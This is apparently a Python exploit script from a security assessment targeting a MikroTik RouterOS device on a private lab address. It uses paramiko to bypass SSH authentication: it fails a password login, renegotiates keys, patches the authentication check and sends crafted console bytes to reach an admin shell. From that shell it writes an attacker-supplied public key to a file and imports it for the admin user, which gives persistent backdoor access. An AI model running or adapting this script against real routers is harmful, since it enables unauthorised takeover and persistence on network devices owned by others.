# Item 2 clean route: use the unauth full-admin console to:
#  1) create /cairn.pub with the throwaway public key using RouterOS script :put ... file=
#  2) /user ssh-keys import public-key-file=cairn.pub user=admin
#  3) print the key list
import socket,time,re,paramiko,sys
HOST,PORT="10.5.0.1",2222
PUB=open("keys/cairn-assessment-2026-12-10.pub").read().strip()
identity=b"0"; mask=b"4294967295"; veof=b"\x04"
def admin_console():
    s=socket.create_connection((HOST,PORT),timeout=10)
    t=paramiko.Transport(s); t.banner_timeout=10; t.auth_timeout=10; t.channel_timeout=10
    t.completion_event=None; t.start_client(timeout=10)
    try: t.auth_password("-2","x")
    except Exception: pass
    t.renegotiate_keys()
    try: t.is_authenticated=lambda:True
    except: pass
    chan=t.open_session(timeout=10); chan.get_pty(term="vt100",width=200,height=50)
    chan.invoke_shell(); time.sleep(0.6)
    chan.send(identity+b"\x00"+mask+b"\x00"+veof+veof)
    buf=b""; end=time.time()+12
    while time.time()<end:
        if chan.recv_ready():
            buf+=chan.recv(65536)
            if b"\x1b[6n" in buf: chan.send(b"\x1b[24;80R"); buf=buf.replace(b"\x1b[6n",b"",1)
            if b"] >" in buf: break
        time.sleep(0.02)
    return t,chan
def run(chan,cmd,settle=1.0,tmo=8):
    chan.send(cmd.encode()+b"\r"); b=b""; end=time.time()+tmo
    while time.time()<end:
        if chan.recv_ready():
            b+=chan.recv(65536)
            if b"] >" in b: break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready(): b+=chan.recv(65536)
    return re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ","",b.decode(errors="replace"))
t,chan=admin_console()
print("[+] unauth full-admin console up")
# Create file with content. RouterOS :put file= appends a line to file.
# Use :put with file= (writes text). Escape quotes.
line=PUB.replace('"','\\"')
cmd=f':put "{line}" file=cairn.pub'
print("RUN:",cmd[:80],"...")
print(run(chan,cmd))
print("=== /file print where name~\"cairn\" ===")
print(run(chan,'/file print where name~"cairn"'))
print("=== import ===")
print(run(chan,'/user ssh-keys import public-key-file=cairn.pub user=admin'))
print("=== /user ssh-keys print detail ===")
print(run(chan,'/user ssh-keys print detail'))
t.close()
